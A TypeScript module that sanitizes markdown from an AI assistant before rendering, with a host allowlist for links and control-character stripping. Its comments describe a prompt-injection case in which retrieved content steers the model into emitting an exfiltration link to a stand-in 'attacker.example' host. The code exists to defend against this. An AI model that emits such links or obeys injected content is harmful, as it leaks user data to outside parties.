import { marked } from 'marked';
import sanitizeHtml from 'sanitize-html';

marked.setOptions({
	gfm: true,
	breaks: true,
});

const ALLOWED_TAGS = [
	'p',
	'br',
	'strong',
	'em',
	'del',
	'code',
	'pre',
	'h1',
	'h2',
	'h3',
	'h4',
	'h5',
	'h6',
	'ul',
	'ol',
	'li',
	'blockquote',
	'a',
	'table',
	'thead',
	'tbody',
	'tr',
	'th',
	'td',
	'hr',
	'span',
	'div',
];

/**
 * Hosts an assistant message may link to.
 *
 * Untrusted markdown — model output — is rendered through `{@html}`, so an `<a>`
 * is a channel and its query string is the payload. `img` is deliberately absent
 * from ALLOWED_TAGS, which closes the automatic-beacon vector; a link still
 * requires a click, but retrieved content can steer the model into emitting
 * `[details](https://attacker.example/?d=…)` with something worth exfiltrating
 * in the query.
 *
 * This is an allowlist rather than a blocklist because the set of hosts a
 * grounded assistant has any business linking to is small and knowable. It cites
 * project documentation through relative `/docs/...` paths, which are unaffected
 * — only absolute URLs are checked.
 *
 * A non-allowlisted link keeps its visible text and loses its href. Dropping the
 * text as well would let injected content silently delete parts of an answer,
 * which is a worse failure than a dead link.
 */
const TRUSTED_LINK_HOSTS = new Set([
	'developer.mozilla.org',
	'github.com',
	'modelcontextprotocol.io',
	'svelte.dev',
	'kit.svelte.dev',
	'vercel.com',
	'www.w3.org',
]);

export interface RenderMarkdownOptions {
	/**
	 * Treat the source as untrusted. ON for anything a model produced.
	 *
	 * Default is `true` — deny by default. The two callers rendering
	 * human-authored content (desk help, blog bodies) opt out explicitly, so a
	 * future AI surface that forgets to think about this gets the safe behaviour
	 * rather than the permissive one.
	 */
	untrusted?: boolean;
}

/** Parsed as a browser does, not matched by prefix: `http:evil.example` leaves the site too. */
function absoluteUrl(href: string): URL | null {
	return URL.canParse(href) ? new URL(href) : null;
}

function buildOptions(untrusted: boolean): sanitizeHtml.IOptions {
	return {
		allowedTags: ALLOWED_TAGS,
		// No `class` for untrusted content: the app's own utility classes could lay a box over the page.
		allowedAttributes: { a: ['href', 'target', 'rel'], ...(untrusted ? {} : { '*': ['class'] }) },
		// `mailto:` is dropped for untrusted content: a mailto href carries
		// `?subject=` and `?body=`, which is the same exfiltration shape as an
		// http query string wearing a different scheme.
		allowedSchemes: untrusted ? ['http', 'https'] : ['http', 'https', 'mailto'],
		allowedSchemesAppliedToAttributes: ['href'],
		allowProtocolRelative: false,
		disallowedTagsMode: 'discard',
		transformTags: {
			// External links open in a new tab with noopener+noreferrer (anti-tabnabbing).
			// Internal/relative links (e.g. Velo's own `/docs/...` references) stay in the
			// same tab so SvelteKit client-routes them — and the chatbot can minimize as the
			// destination page takes over. Only absolute http(s) URLs are treated as external.
			a: (_tagName, attribs) => {
				const url = absoluteUrl(attribs.href ?? '');
				if (untrusted && url && !TRUSTED_LINK_HOSTS.has(url.hostname)) {
					// Keep the text, drop the link. `span` survives ALLOWED_TAGS, so the
					// words stay exactly where the author put them.
					return { tagName: 'span', attribs: {} };
				}
				if (url && /^https?:$/.test(url.protocol)) {
					return {
						tagName: 'a',
						attribs: { ...attribs, rel: 'noopener noreferrer', target: '_blank' },
					};
				}
				const { target: _dropTarget, ...rest } = attribs;
				return { tagName: 'a', attribs: rest };
			},
		},
	};
}

const UNTRUSTED_OPTIONS = buildOptions(true);
const AUTHORED_OPTIONS = buildOptions(false);

/**
 * Strip control characters before sanitisation, closing the historical
 * control-char-in-href bypass class (a NUL inside the scheme).
 *
 * Tab (09), newline (0A) and carriage return (0D) are deliberately KEPT.
 * Markdown block structure is made of them: stripping the whole 00-1F range
 * collapsed every list, heading and fenced block into one run-on paragraph, so
 * an assistant's entire answer rendered as a single line of prose.
 *
 * Keeping them does not reopen the bypass: a markdown destination ends at the first
 * whitespace, and in raw HTML sanitize-html judges the href with the whitespace removed.
 * Pinned by test rather than trusted.
 */
// biome-ignore lint/suspicious/noControlCharactersInRegex: intentional - this regex strips control characters before HTML sanitisation
const CONTROL_CHARS_RE = /[\u0000-\u0008\u000B\u000C\u000E-\u001F\u007F]/g;

const parseMarkdown = (source: string) =>
	marked.parse(source.replace(CONTROL_CHARS_RE, ''), { async: false }) as string;

/** The document a relative link leads to, as the value of `data-document`; null leaves only the link's text. */
export type LinkedDocument = (target: string) => string | null;

/** The picture of the project at a relative address, as the value of `data-asset`; null leaves only its description. */
export type LinkedPicture = (target: string) => string | null;

const WORDS_ONLY: sanitizeHtml.Transformer = () => ({ tagName: 'span', attribs: {} });

/** The sign of a checkbox, on or off. */
export const taskSign = (isDone: boolean) => (isDone ? '☑' : '☐');

function documentOptions(linkedDocument: LinkedDocument, linkedPicture: LinkedPicture): sanitizeHtml.IOptions {
	return {
		...UNTRUSTED_OPTIONS,
		allowedTags: [...ALLOWED_TAGS, 'button', 'img'],
		allowedAttributes: {
			a: ['href', 'target', 'rel'],
			button: ['type', 'data-document', 'data-task', 'role', 'aria-checked'],
			img: ['alt', 'data-asset'],
			span: ['data-picture'],
			ol: ['start'],
			th: ['align'],
			td: ['align'],
		},
		allowedSchemes: ['http', 'https', 'mailto'],
		transformTags: {
			a: (_tagName, { href = '' }): sanitizeHtml.Tag => {
				const url = absoluteUrl(href);
				if (url && /^(?:https?|mailto):$/.test(url.protocol))
					return { tagName: 'a', attribs: { href, target: '_blank', rel: 'noopener noreferrer' } };
				const linked = url ? null : linkedDocument(href);
				return linked === null
					? { tagName: 'span', attribs: {} }
					: { tagName: 'button', attribs: { type: 'button', 'data-document': linked } };
			},
			button: WORDS_ONLY,
			img: (_tagName, { alt = '', src = '' }): sanitizeHtml.Tag => {
				const linked = absoluteUrl(src) ? null : linkedPicture(src);
				return linked === null
					? { tagName: 'span', attribs: { 'data-picture': '' }, text: alt || src }
					: { tagName: 'img', attribs: { alt, 'data-asset': linked } };
			},
			input: (_tagName, attribs): sanitizeHtml.Tag => {
				if (attribs.type !== 'checkbox') return { tagName: 'span', attribs: {}, text: '' };
				const isDone = 'checked' in attribs;
				return {
					tagName: 'button',
					attribs: { type: 'button', role: 'checkbox', 'aria-checked': String(isDone), 'data-task': '' },
					text: taskSign(isDone),
				};
			},
		},
	};
}

/**
 * A person's own document, which may come from anybody. Showing it asks no server for anything, also not when the
 * pointer rests on a link: only links to other sites stay links, and they wait for a click. An `img` names a
 * picture of the project and has no address, because the reader has to be given the file by whoever draws this. A
 * checkbox is a button with `data-task`, and does nothing unless whoever draws this makes it.
 */
export const renderDocument = (
	source: string,
	linkedDocument: LinkedDocument,
	linkedPicture: LinkedPicture = () => null,
): string => sanitizeHtml(parseMarkdown(source), documentOptions(linkedDocument, linkedPicture));

/** Parse markdown to sanitized HTML. Sync, safe for chat rendering. SSR-compatible. */
export function renderMarkdown(source: string, options: RenderMarkdownOptions = {}): string {
	const untrusted = options.untrusted ?? true;
	return sanitizeHtml(parseMarkdown(source), untrusted ? UNTRUSTED_OPTIONS : AUTHORED_OPTIONS);
}
